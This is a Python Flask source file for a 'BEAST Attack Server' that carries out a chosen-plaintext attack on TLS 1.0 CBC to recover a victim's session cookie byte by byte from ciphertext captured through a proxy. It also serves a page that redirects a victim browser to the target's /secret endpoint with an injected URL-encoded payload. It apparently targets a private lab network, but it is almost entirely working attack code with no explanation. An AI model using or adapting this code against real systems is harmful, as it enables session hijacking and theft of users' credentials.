import os
import json
import base64
import socket
import ssl
import logging
from urllib.parse import quote
from logging.handlers import RotatingFileHandler
from pwn import *
from flask import Flask, ctx, request, jsonify, render_template, Response, redirect
from flask_cors import CORS

app = Flask(__name__)
CORS(app, 
     supports_credentials=True, 
     origins=["https://192.168.160.1", "https://192.168.160.1:4444"])  # thêm origin của victim browser


# Logging configuration
LOG_DIR = os.environ.get("LOG_DIR", "/logs")
LOG_FILE = os.path.join(LOG_DIR, "attacker_server.log")
os.makedirs(LOG_DIR, exist_ok=True)

logger = logging.getLogger("attacker_server")
logger.setLevel(logging.INFO)
if not logger.handlers:
    file_handler = RotatingFileHandler(LOG_FILE, maxBytes=2 * 1024 * 1024, backupCount=3, encoding="utf-8")
    file_handler.setFormatter(logging.Formatter("%(asctime)s %(levelname)s %(message)s"))
    logger.addHandler(file_handler)


# Configuration
TARGET_SERVER_HOST = os.environ.get("TARGET_SERVER_HOST", "192.168.160.1")
TARGET_SERVER_PORT = int(os.environ.get("TARGET_SERVER_PORT", "443"))
PROXY_HOST = os.environ.get("PROXY_HOST", "localhost")
PROXY_PORT = int(os.environ.get("PROXY_PORT", "1337"))
PAYLOAD_PATH = os.environ.get("PAYLOAD_PATH", "/payload.txt")
TLS_CERT_PATH = os.environ.get("TLS_CERT_PATH", "/etc/ssl/beast/cert.pem")
TLS_KEY_PATH = os.environ.get("TLS_KEY_PATH", "/etc/ssl/beast/key.pem")
TLS_CIPHERS = os.environ.get("TLS_CIPHERS", "AES128-SHA:AES256-SHA:DES-CBC3-SHA")

PREFIX = 'Cookie: session='
KNOWN_SECRET = b''
PRE_LENGTH = 37
ALPHABET = '0123456789abcdef'

class AttackState:
    def __init__(self):
        self.recovered_bytes = KNOWN_SECRET
        self.block_position = 0
        self.true_block = None
        self.true_pre_block = None
        self.iv_block = None
        self.is_running = False
        self.ciphertext_stream = None
        self.guess_index = 0
        self.secret_length = 32
        self.valid_plaintext = False
        self.process_count = 0
    
    def reset(self, preserve_running=False):
        logger.debug(
            "Resetting attack state | preserve_running=%s prev_running=%s recovered_len=%d recovered_hex=%s guess_index=%d block_position=%d valid_plaintext=%s process_count=%d",
            preserve_running,
            self.is_running,
            len(self.recovered_bytes),
            self.recovered_bytes.hex(),
            self.guess_index,
            self.block_position,
            self.valid_plaintext,
            self.process_count,
        )
        if self.ciphertext_stream is not None:
            try:
                self.ciphertext_stream.close()
            except Exception as exc:
                logger.debug("Failed to close ciphertext stream cleanly during reset: %s", exc)
        self.ciphertext_stream = None
        self.true_block = None
        self.true_pre_block = None
        self.iv_block = None
        self.block_position = 0
        self.guess_index = 0
        if not preserve_running:
            self.is_running = False
        self.valid_plaintext = False
        self.process_count = 0


class CipherStream:
    def __init__(self, host, port):
        self.sock = remote(host, port)
        self.sock.sendlineafter(b"> ", b"stream")
        self.sock.recvline()
    
    def __iter__(self):
        return self
    
    def __next__(self):
        try:
            data = self.sock.recvline(timeout=5)
            data = json.loads(data.decode())
            while data["direction"] == "server->client" or data['parsed']['content_type'] != "Application Data":
                data = self.sock.recvline(timeout=5)
                data = json.loads(data.decode())
            ciphertext = bytes.fromhex(data['parsed']['application_data'])
            logger.debug(
                "CipherStream frame received | direction=%s content_type=%s ciphertext_len=%d ciphertext_hex=%s",
                data.get("direction"),
                data.get("parsed", {}).get("content_type"),
                len(ciphertext),
                ciphertext.hex(),
            )
            return ciphertext
        except Exception as exc:
            logger.warning("Proxy stream ended or invalid data: %s", exc)
            raise StopIteration
    
    def next(self):
        return self.__next__()
    
    def close(self):
        try:
            self.sock.shutdown(socket.SHUT_RDWR)
        except:
            pass
        self.sock.close()
    
    def is_closed(self):
        try:
            self.sock.recv()
            return False
        except EOFError:
            return True


attack_state = AttackState()


def generate_guess():
    def get_utf8(bytes_seq):
        last = bytes_seq[0]
        append_char = 0x80
        if last == 0xf0 or last == 0xe0:
            append_char = 0xa0
        for i in range(4):
            try:
                return True, (bytes_seq + bytes([append_char] * i)).decode("utf-8")
            except UnicodeDecodeError:
                continue
        return False, bytes_seq.decode("utf-8", errors="ignore")
    
    guess_index = 4
    craft_plaintext = (PREFIX.encode() + bytes(attack_state.recovered_bytes))[-15:] + bytes([ord(ALPHABET[guess_index])])
    logger.debug(
        "generate_guess base | recovered_len=%d guess_index=%d guess_char=%s base_plaintext_hex=%s",
        len(attack_state.recovered_bytes),
        guess_index,
        ALPHABET[guess_index],
        craft_plaintext.hex(),
    )
    
    craft_plaintext = xor(craft_plaintext, attack_state.true_block)
    craft_plaintext_with_iv = xor(craft_plaintext, attack_state.iv_block)[-15:]
    logger.debug(
        "generate_guess xor | true_block=%s iv_block=%s crafted_plaintext_hex=%s crafted_with_iv_hex=%s",
        attack_state.true_block.hex() if attack_state.true_block else None,
        attack_state.iv_block.hex() if attack_state.iv_block else None,
        craft_plaintext.hex(),
        craft_plaintext_with_iv.hex(),
    )

    is_valid, craft_utf8 = get_utf8(craft_plaintext_with_iv)
    craft_utf8_hex = craft_utf8.encode("utf-8", errors="ignore").hex()

    if is_valid:
        logger.info(
            "Generated guess | guess_char=%s guess_index=%d valid_utf8=True guess_utf8_hex=%s crafted_with_iv_hex=%s",
            ALPHABET[guess_index],
            guess_index,
            craft_utf8_hex,
            craft_plaintext_with_iv.hex(),
        )
    
    if craft_plaintext[0] == attack_state.iv_block[0]:
        logger.info("Crafted plaintext first byte matches IV first byte | byte=0x%02x", craft_plaintext[0])

    if is_valid and craft_plaintext[0] == attack_state.iv_block[0]:
        attack_state.valid_plaintext = True
        logger.info(
            "Crafted guess is valid UTF-8 and first byte matches IV | guess_char=%s guess_index=%d valid_utf8=True iv_match=True",
            ALPHABET[guess_index],
            guess_index,
        )
    
    return craft_utf8   


@app.route("/start", methods=["POST"])
def start():
    if attack_state.is_running:
        logger.warning("start called while already running")
        return jsonify({"error": "Attack already running"}), 400

    attack_state.reset(preserve_running=True)

    try:
        context.log_level = "info"
        attack_state.ciphertext_stream = CipherStream(PROXY_HOST, PROXY_PORT)
        logger.debug(
            "Proxy stream connected | proxy=%s:%s target=%s:%s",
            PROXY_HOST,
            PROXY_PORT,
            TARGET_SERVER_HOST,
            TARGET_SERVER_PORT,
        )
    except Exception as exc:
        attack_state.reset()
        logger.exception("Failed to connect proxy at %s:%s", PROXY_HOST, PROXY_PORT)
        return jsonify({"error": f"Failed to connect proxy: {exc}"}), 500

    attack_state.is_running = True

    logger.info("Attack started | target=%s:%s proxy=%s:%s", TARGET_SERVER_HOST, TARGET_SERVER_PORT, PROXY_HOST, PROXY_PORT)    
    return jsonify({"status": "Attack started"})


@app.route("/stop", methods=["POST"])
def stop():
    if not attack_state.is_running:
        logger.warning("stop called while not running")
        return jsonify({"error": "Attack is not running"}), 400

    attack_state.reset()
    logger.debug(
        "Attack state after stop | is_running=%s recovered_hex=%s",
        attack_state.is_running,
        attack_state.recovered_bytes.hex(),
    )
    logger.info("Attack stopped by user")
    return jsonify({"status": "Attack stopped"})


@app.route("/get_padding", methods=["GET"])
def get_padding():
    length = PRE_LENGTH + 5 + len(attack_state.recovered_bytes)
    padding_length = ((16 - (length % 16)) % 16) - 1
    if padding_length < 0:
        padding_length += 16
    padding = "A" * padding_length
    attack_state.block_position = (length + padding_length) // 16
    logger.debug(
        "get_padding computed | pre_length=%d recovered_len=%d recovered_hex=%s total_len=%d padding_len=%d padding_hex=%s block_position=%d",
        PRE_LENGTH,
        len(attack_state.recovered_bytes),
        attack_state.recovered_bytes.hex(),
        length,
        padding_length,
        padding.encode("utf-8").hex(),
        attack_state.block_position,
    )
    return jsonify({"padding": padding})


@app.route("/connect_socket_ack", methods=["GET"])
def connect_socket_ack():
    if not attack_state.is_running:
        return jsonify({"error": "Attack is not running"}), 400
    if attack_state.ciphertext_stream is None:
        return jsonify({"error": "Ciphertext stream is not initialized"}), 400

    try:
        ciphertext = attack_state.ciphertext_stream.__next__()
    except StopIteration:
        logger.warning("connect_socket_ack failed: no ciphertext available from proxy")
        return jsonify({"error": "No ciphertext available from proxy"}), 502

    logger.debug(
        "connect_socket_ack ciphertext received | len=%d ciphertext_hex=%s",
        len(ciphertext),
        ciphertext.hex(),
    )

    if len(ciphertext) < 32:
        return jsonify({"error": "Ciphertext is too short to extract blocks"}), 502
    
    # heuristic to determine block position
    attack_state.iv_block = ciphertext[-16:]

    index = attack_state.block_position * 16
    attack_state.true_block = ciphertext[index:index+16]
    attack_state.true_pre_block = ciphertext[index-16:index]
    logger.debug(
        "connect_socket_ack blocks | block_position=%d index=%d true_block=%s true_pre_block=%s iv_block=%s",
        attack_state.block_position,
        index,
        attack_state.true_block.hex(),
        attack_state.true_pre_block.hex(),
        attack_state.iv_block.hex(),
    )

    attack_state.guess_index = 0

    guess = generate_guess()

    return jsonify({"status": "Socket connected and initial blocks extracted", "guess": guess})


@app.route("/get_plaintext", methods=["GET"])
def get_plaintext():
    if not attack_state.is_running:
        return jsonify({"error": "Attack is not running"}), 400
    if attack_state.ciphertext_stream is None:
        return jsonify({"error": "Ciphertext stream is not initialized"}), 400

    try:
        ciphertext = attack_state.ciphertext_stream.__next__()
    except StopIteration:
        logger.warning("get_plaintext failed: no ciphertext available from proxy")
        return jsonify({"error": "No ciphertext available from proxy"}), 502

    logger.debug(
        "get_plaintext ciphertext received | len=%d ciphertext_hex=%s first_block_hex=%s guess_index=%d recovered_len=%d recovered_hex=%s valid_plaintext=%s",
        len(ciphertext),
        ciphertext.hex(),
        ciphertext[:16].hex() if len(ciphertext) >= 16 else None,
        attack_state.guess_index,
        len(attack_state.recovered_bytes),
        attack_state.recovered_bytes.hex(),
        attack_state.valid_plaintext,
    )

    if attack_state.true_block is None:
        return jsonify({"error": "Target block is not initialized. Call /connect_socket_ack first"}), 400
    if len(ciphertext) < 16:
        return jsonify({"error": "Ciphertext is too short"}), 502
    
    attack_state.iv_block = ciphertext[-16:]
    logger.debug("get_plaintext iv updated | iv_block=%s", attack_state.iv_block.hex())
    
    reset_socket = False
    found = False

    if not attack_state.valid_plaintext:
        guess = generate_guess()
        logger.debug(
            "get_plaintext generated crafted guess | guess=%r guess_hex=%s",
            guess,
            guess.encode("utf-8", errors="ignore").hex(),
        )
        return jsonify({"status": "Crafted guess generated", "guess": guess})

    attack_state.process_count += 1
    if attack_state.process_count % 1000 == 0:
        logger.info(
            "valid_plaintext progress | processed=%d recovered_len=%d guess_index=%d",
            attack_state.process_count,
            len(attack_state.recovered_bytes),
            attack_state.guess_index,
        )
    
    if ciphertext[:16] == attack_state.true_block:
        found = True
        attack_state.recovered_bytes += bytes([ord(ALPHABET[attack_state.guess_index])])
        recovered_text = bytes(attack_state.recovered_bytes).decode(errors="ignore")
        logger.debug(
            "get_plaintext match details | first_block=%s true_block=%s recovered_text=%s recovered_hex=%s",
            ciphertext[:16].hex(),
            attack_state.true_block.hex(),
            recovered_text,
            attack_state.recovered_bytes.hex(),
        )
        logger.info("match found | char=%s recovered_len=%d", ALPHABET[attack_state.guess_index], len(attack_state.recovered_bytes))

        if len(attack_state.recovered_bytes) >= attack_state.secret_length:
            logger.info("attack complete | recovered_len=%d", len(attack_state.recovered_bytes))
            attack_state.reset()
    else:
        attack_state.guess_index = (attack_state.guess_index + 1)
        logger.debug(
            "get_plaintext mismatch | first_block=%s true_block=%s next_guess_index=%d",
            ciphertext[:16].hex(),
            attack_state.true_block.hex(),
            attack_state.guess_index,
        )
        if attack_state.guess_index >= len(ALPHABET):
            reset_socket = True
            logger.debug("get_plaintext reached end of alphabet | reset_socket=True")

    return jsonify({"status": "Plaintext block processed", "found": found, "reset_socket": reset_socket})


@app.route("/status", methods=["GET"])
def status():
    recovered = bytes(attack_state.recovered_bytes)
    logger.debug(
        "status requested | is_running=%s recovered_len=%d recovered_hex=%s guess_index=%d secret_length=%d",
        attack_state.is_running,
        len(recovered),
        recovered.hex(),
        attack_state.guess_index,
        attack_state.secret_length,
    )
    return jsonify({
        "is_running": attack_state.is_running,
        "recovered_bytes": recovered.decode(errors='ignore'),
        "recovered_hex": recovered.hex(),
        "num_bytes": len(recovered),
        "guess_index": attack_state.guess_index,
        "secret_length": attack_state.secret_length
    })


@app.route("/", methods=["GET"])
def root():
    try:
        with open(PAYLOAD_PATH, "r", encoding="utf-8") as payload_file:
            payload_content = payload_file.read().strip()
    except OSError as exc:
        logger.exception("Cannot read payload file at %s", PAYLOAD_PATH)
        return jsonify({"error": f"Cannot read payload file: {exc}"}), 500

    encoded_payload = quote(payload_content, safe="")
    logger.info(
        "payload loaded | raw_len=%d raw_hex=%s encoded_len=%d payload_path=%s",
        len(payload_content),
        payload_content.encode("utf-8", errors="ignore")[:100] + b"...",
        len(encoded_payload),
        PAYLOAD_PATH,
    )

    target_url = f"https://192.168.160.1:{TARGET_SERVER_PORT}/secret?error={encoded_payload}"
    logger.info("Injecting JS redirect to victim | url=%s", target_url[:100] + "...")

    html = f"""<!DOCTYPE html>
<html>
<head>
  <meta http-equiv="refresh" content="0; url={target_url}">
</head>
<body>
  <script type="text/javascript">
    window.location.href = "{target_url}";
  </script>
  <noscript>
    <a href="{target_url}">Click here</a>
  </noscript>
</body>
</html>"""
    return html, 200, {"Content-Type": "text/html"}


if __name__ == "__main__":
    print("=" * 60)
    print("BEAST Attack Server with SSL/TLS")
    print("=" * 60)
    print(f"Target Server: {TARGET_SERVER_HOST}:{TARGET_SERVER_PORT}")
    print(f"Proxy Server: {PROXY_HOST}:{PROXY_PORT}")
    print(f"SSL Certificate: {TLS_CERT_PATH}")
    print(f"SSL Key: {TLS_KEY_PATH}")
    print("=" * 60)
    print(f"Log file: {LOG_FILE}")
    logger.info("Attacker server booting | target=%s:%s proxy=%s:%s", TARGET_SERVER_HOST, TARGET_SERVER_PORT, PROXY_HOST, PROXY_PORT)
    ssl_context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ssl_context.minimum_version = ssl.TLSVersion.TLSv1
    ssl_context.maximum_version = ssl.TLSVersion.TLSv1
    ssl_context.set_ciphers(TLS_CIPHERS)
    ssl_context.options |= ssl.OP_NO_TICKET
    ssl_context.load_cert_chain(certfile=TLS_CERT_PATH, keyfile=TLS_KEY_PATH)
    app.run(host="0.0.0.0", port=4444, ssl_context=ssl_context, threaded=True)
